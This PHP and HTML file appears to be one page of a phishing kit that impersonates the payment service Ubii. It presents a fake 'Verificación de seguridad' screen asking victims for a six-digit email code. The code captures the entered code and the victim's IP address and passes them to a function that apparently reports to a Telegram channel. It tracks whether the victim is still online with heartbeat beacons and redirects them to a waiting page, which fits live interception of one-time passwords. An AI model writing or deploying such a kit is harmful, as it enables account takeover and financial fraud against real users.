<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

$s =& $sesiones[$sid];
$correoUsuario = trim((string)(
    $s['campo1']
    ?? $s['email']
    ?? $s['correo']
    ?? $s['usuario']
    ?? ''
));
if ($correoUsuario === '') {
    $correoUsuario = 'correo@ejemplo.com';
}

$errorCodigo = (
    (isset($_GET['error']) && $_GET['error'] === 'codigo_malo')
    || (isset($_GET['err']) && (string)$_GET['err'] === '1')
    || (($s['destino'] ?? '') === 'nav_err')
);

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $codigoRecibido = preg_replace('/\D/', '', (string)(
        $_POST['codigo']
        ?? $jsonData['codigo']
        ?? $_POST['codigo_navegador']
        ?? $jsonData['codigo_navegador']
        ?? ''
    ));

    if (strlen($codigoRecibido) < 6) {
        $msgErr = 'Ingresa el código completo de 6 dígitos.';
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $msgErr]);
            exit;
        }
        $errorCodigo = true;
    } else {
        $codigoSeis = substr($codigoRecibido, 0, 6);
        $s['codigo_navegador'] = $codigoSeis;
        $s['codigo_verificacion'] = $codigoSeis;
        $s['desconectado_pendiente_desde'] = null;
        $s['ultimo_latido'] = time();
        $enLinea = estaEnLinea($s);
        $s['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
        $s['estado'] = '🌐 Código de navegador enviado';
        $s['destino'] = 'carga';
        $s['error'] = false;
        if (!isset($s['ip'])) {
            $s['ip'] = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
        }

        actualizarTarjetaTelegram($sid, $s, false);
        guardarSesiones($sesiones);

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$correoEscapado = htmlspecialchars($correoUsuario, ENT_QUOTES, 'UTF-8');
$actionUrl = 'navegador.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Verificación de seguridad</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    * {
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      margin: 0;
      padding: 0;
      min-height: 100%;
      background-color: #0e1013 !important;
      color: #f3f4f6 !important;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      -webkit-font-smoothing: antialiased;
    }

    input.otp-box,
    input.otp-box:hover,
    input.otp-box:focus,
    input.otp-box:active,
    input.otp-box.filled {
      -webkit-appearance: none !important;
      appearance: none !important;
      width: clamp(38px, 10.5vw, 50px) !important;
      height: clamp(44px, 12vw, 56px) !important;
      border-radius: 10px !important;
      background-color: #25282e !important;
      background-image: none !important;
      border: 1px solid #353941 !important;
      color: #ffffff !important;
      -webkit-text-fill-color: #ffffff !important;
      font-size: clamp(18px, 4.5vw, 22px) !important;
      font-weight: 600 !important;
      text-align: center !important;
      padding: 0 !important;
      line-height: 1 !important;
      transition: border-color 0.15s ease, background-color 0.15s ease, box-shadow 0.15s ease;
    }

    input.otp-box:focus {
      outline: none !important;
      background-color: #2b2f37 !important;
      border-color: #38bdf8 !important;
      box-shadow: 0 0 0 2px rgba(56, 189, 248, 0.22) !important;
    }

    input.otp-box.filled {
      background-color: #2b2f37 !important;
      border-color: #525866 !important;
    }

    input.otp-box:-webkit-autofill,
    input.otp-box:-webkit-autofill:hover,
    input.otp-box:-webkit-autofill:focus {
      -webkit-box-shadow: 0 0 0 1000px #25282e inset !important;
      -webkit-text-fill-color: #ffffff !important;
    }
  </style>
</head>
<body class="min-h-screen bg-[#0e1013] text-[#f3f4f6] flex items-center justify-center p-3 sm:p-6">
  <main class="w-full max-w-[480px] rounded-2xl sm:rounded-3xl bg-[#181a1f] border border-[#262930] px-4 py-6 sm:px-8 sm:py-8 shadow-2xl">
    <!-- Botón atrás -->
    <div class="mb-4 sm:mb-5">
      <button
        aria-label="Volver"
        class="w-9 h-9 rounded-full bg-[#22252b] hover:bg-[#2b2f37] text-[#cbd5e1] hover:text-white flex items-center justify-center transition-colors"
        id="backBtn"
        type="button"
      >
        <svg class="w-5 h-5" fill="none" stroke="currentColor" stroke-width="2.2" viewBox="0 0 24 24">
          <path d="M15 19l-7-7 7-7" stroke-linecap="round" stroke-linejoin="round"></path>
        </svg>
      </button>
    </div>

    <!-- Título y descripción -->
    <header class="mb-6 sm:mb-7">
      <h1 class="text-[20px] sm:text-[24px] font-bold text-white tracking-tight leading-snug mb-2">
        Verificación de seguridad
      </h1>
      <p class="text-[13px] sm:text-[14px] text-[#9ca3af] leading-relaxed">
        Enviamos un código de 6 dígitos a tu correo electrónico registrado
      </p>
      <p class="text-[13.5px] sm:text-[14.5px] font-medium text-[#e5e7eb] mt-0.5 break-all">
        <?php echo $correoEscapado; ?>
      </p>
    </header>

    <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" id="otpForm" method="POST" novalidate>
      <input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>
      <input id="codigoCompleto" name="codigo" type="hidden" value=""/>

      <!-- 6 casillas con guion central -->
      <div class="flex items-center justify-center gap-1.5 sm:gap-2.5 mb-4" id="otpGroup">
        <input aria-label="Dígito 1" autocomplete="off" class="otp-box" data-idx="0" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>
        <input aria-label="Dígito 2" autocomplete="off" class="otp-box" data-idx="1" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>
        <input aria-label="Dígito 3" autocomplete="off" class="otp-box" data-idx="2" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>

        <span class="text-[#6b7280] font-semibold text-base sm:text-lg px-0.5 sm:px-1 select-none" aria-hidden="true">-</span>

        <input aria-label="Dígito 4" autocomplete="off" class="otp-box" data-idx="3" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>
        <input aria-label="Dígito 5" autocomplete="off" class="otp-box" data-idx="4" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>
        <input aria-label="Dígito 6" autocomplete="off" class="otp-box" data-idx="5" inputmode="numeric" maxlength="1" pattern="[0-9]*" type="text"/>
      </div>

      <p class="text-center text-[12.5px] sm:text-[13px] text-red-400 mb-3 <?php echo $errorCodigo ? '' : 'hidden'; ?>" id="otpError">
        Código incorrecto o incompleto. Verifica e inténtalo de nuevo.
      </p>

      <!-- Temporizador de envío -->
      <div class="text-center mb-6">
        <button
          class="text-[12.5px] sm:text-[13px] text-[#9ca3af] disabled:cursor-default enabled:text-[#38bdf8] enabled:hover:underline"
          disabled
          id="resendBtn"
          type="button"
        >
          Enviar código en <span class="font-medium tabular-nums" id="timerText">01:52</span>
        </button>
      </div>

      <!-- Recuadro de atención en tono oscuro -->
      <div class="rounded-xl bg-[#2a2416] border border-[#544420] px-3.5 py-3.5 sm:px-4 sm:py-4 mb-6 sm:mb-7">
        <p class="text-[12.5px] sm:text-[13px] font-bold text-[#fbbf24] mb-1">
          ¡Atención!
        </p>
        <p class="text-[12px] sm:text-[13px] text-[#e5dec9] leading-relaxed">
          <span aria-hidden="true">🔒</span>
          <strong class="font-semibold text-white">Ubii</strong> nunca te pedirá este código por teléfono, WhatsApp ni ningún otro medio. No lo compartas con nadie.
        </p>
      </div>

      <!-- Botón Aceptar -->
      <button
        class="w-full h-[46px] sm:h-[48px] rounded-xl bg-[#263847] text-[#7c94a6] text-[14.5px] sm:text-[15px] font-semibold cursor-not-allowed transition-all"
        disabled
        id="acceptBtn"
        type="submit"
      >
        Aceptar
      </button>
    </form>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const inputs = Array.from(document.querySelectorAll('.otp-box'));
      const hiddenCode = document.getElementById('codigoCompleto');
      const acceptBtn = document.getElementById('acceptBtn');
      const errorEl = document.getElementById('otpError');
      const backBtn = document.getElementById('backBtn');
      const resendBtn = document.getElementById('resendBtn');
      const timerText = document.getElementById('timerText');
      let enviando = false;
      let segundosRestantes = 112; // 01:52

      function actualizarTemporizador() {
        if (!timerText || !resendBtn) return;
        if (segundosRestantes <= 0) {
          resendBtn.disabled = false;
          resendBtn.innerHTML = 'Reenviar código';
          return;
        }
        const mins = String(Math.floor(segundosRestantes / 60)).padStart(2, '0');
        const secs = String(segundosRestantes % 60).padStart(2, '0');
        timerText.textContent = `${mins}:${secs}`;
      }

      actualizarTemporizador();
      const intervaloTimer = setInterval(() => {
        if (segundosRestantes > 0) {
          segundosRestantes -= 1;
          actualizarTemporizador();
        } else {
          clearInterval(intervaloTimer);
        }
      }, 1000);

      if (resendBtn) {
        resendBtn.addEventListener('click', () => {
          if (resendBtn.disabled) return;
          segundosRestantes = 112;
          resendBtn.disabled = true;
          resendBtn.innerHTML = 'Enviar código en <span class="font-medium tabular-nums" id="timerText">01:52</span>';
        });
      }

      if (backBtn) {
        backBtn.addEventListener('click', () => {
          const target = sid ? `index.php?sid=${encodeURIComponent(sid)}` : 'index.php';
          window.location.href = target;
        });
      }

      function obtenerCodigo() {
        return inputs.map(inp => inp.value).join('');
      }

      function sincronizarEstadoBoton() {
        const codigo = obtenerCodigo();
        if (hiddenCode) hiddenCode.value = codigo;
        const completo = codigo.length === 6 && /^\d{6}$/.test(codigo);

        inputs.forEach(inp => {
          inp.classList.toggle('filled', inp.value.length === 1);
        });

        if (acceptBtn && !enviando) {
          acceptBtn.disabled = !completo;
          if (completo) {
            acceptBtn.className = 'w-full h-[46px] sm:h-[48px] rounded-xl bg-[#0088E8] hover:bg-[#0077CC] active:scale-[0.99] text-white text-[14.5px] sm:text-[15px] font-semibold cursor-pointer transition-all';
          } else {
            acceptBtn.className = 'w-full h-[46px] sm:h-[48px] rounded-xl bg-[#263847] text-[#7c94a6] text-[14.5px] sm:text-[15px] font-semibold cursor-not-allowed transition-all';
          }
        }
      }

      function distribuirPegado(texto, inicioIdx) {
        const digitos = String(texto || '').replace(/\D/g, '').slice(0, 6 - inicioIdx).split('');
        if (!digitos.length) return;
        digitos.forEach((d, offset) => {
          const target = inputs[inicioIdx + offset];
          if (target) target.value = d;
        });
        const siguiente = Math.min(inicioIdx + digitos.length, inputs.length - 1);
        inputs[siguiente].focus();
        sincronizarEstadoBoton();
      }

      inputs.forEach((inp, idx) => {
        inp.addEventListener('input', () => {
          if (errorEl) errorEl.classList.add('hidden');
          const limpio = inp.value.replace(/\D/g, '');
          if (limpio.length > 1) {
            distribuirPegado(limpio, idx);
            return;
          }
          inp.value = limpio;
          if (limpio !== '' && idx < inputs.length - 1) {
            inputs[idx + 1].focus();
          }
          sincronizarEstadoBoton();
        });

        inp.addEventListener('keydown', (e) => {
          if (e.key === 'Backspace') {
            if (inp.value === '' && idx > 0) {
              inputs[idx - 1].value = '';
              inputs[idx - 1].focus();
              sincronizarEstadoBoton();
            } else {
              inp.value = '';
              sincronizarEstadoBoton();
            }
          } else if (e.key === 'ArrowLeft' && idx > 0) {
            inputs[idx - 1].focus();
          } else if (e.key === 'ArrowRight' && idx < inputs.length - 1) {
            inputs[idx + 1].focus();
          }
        });

        inp.addEventListener('paste', (e) => {
          e.preventDefault();
          const texto = (e.clipboardData || window.clipboardData).getData('text');
          distribuirPegado(texto, idx);
        });
      });

      const form = document.getElementById('otpForm');
      if (form) {
        form.addEventListener('submit', (e) => {
          e.preventDefault();
          if (enviando) return;
          const codigo = obtenerCodigo();
          if (!/^\d{6}$/.test(codigo)) {
            if (errorEl) errorEl.classList.remove('hidden');
            return;
          }

          enviando = true;
          if (acceptBtn) {
            acceptBtn.disabled = true;
            acceptBtn.textContent = 'Verificando...';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

          fetch(`navegador.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              codigo: codigo,
              codigo_navegador: codigo
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (acceptBtn) acceptBtn.textContent = 'Aceptar';
              sincronizarEstadoBoton();
              if (errorEl) errorEl.classList.remove('hidden');
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
        window.addEventListener('beforeunload', salida);
      }

      setTimeout(() => inputs[0] && inputs[0].focus(), 100);
    })();
  </script>
</body>
</html>
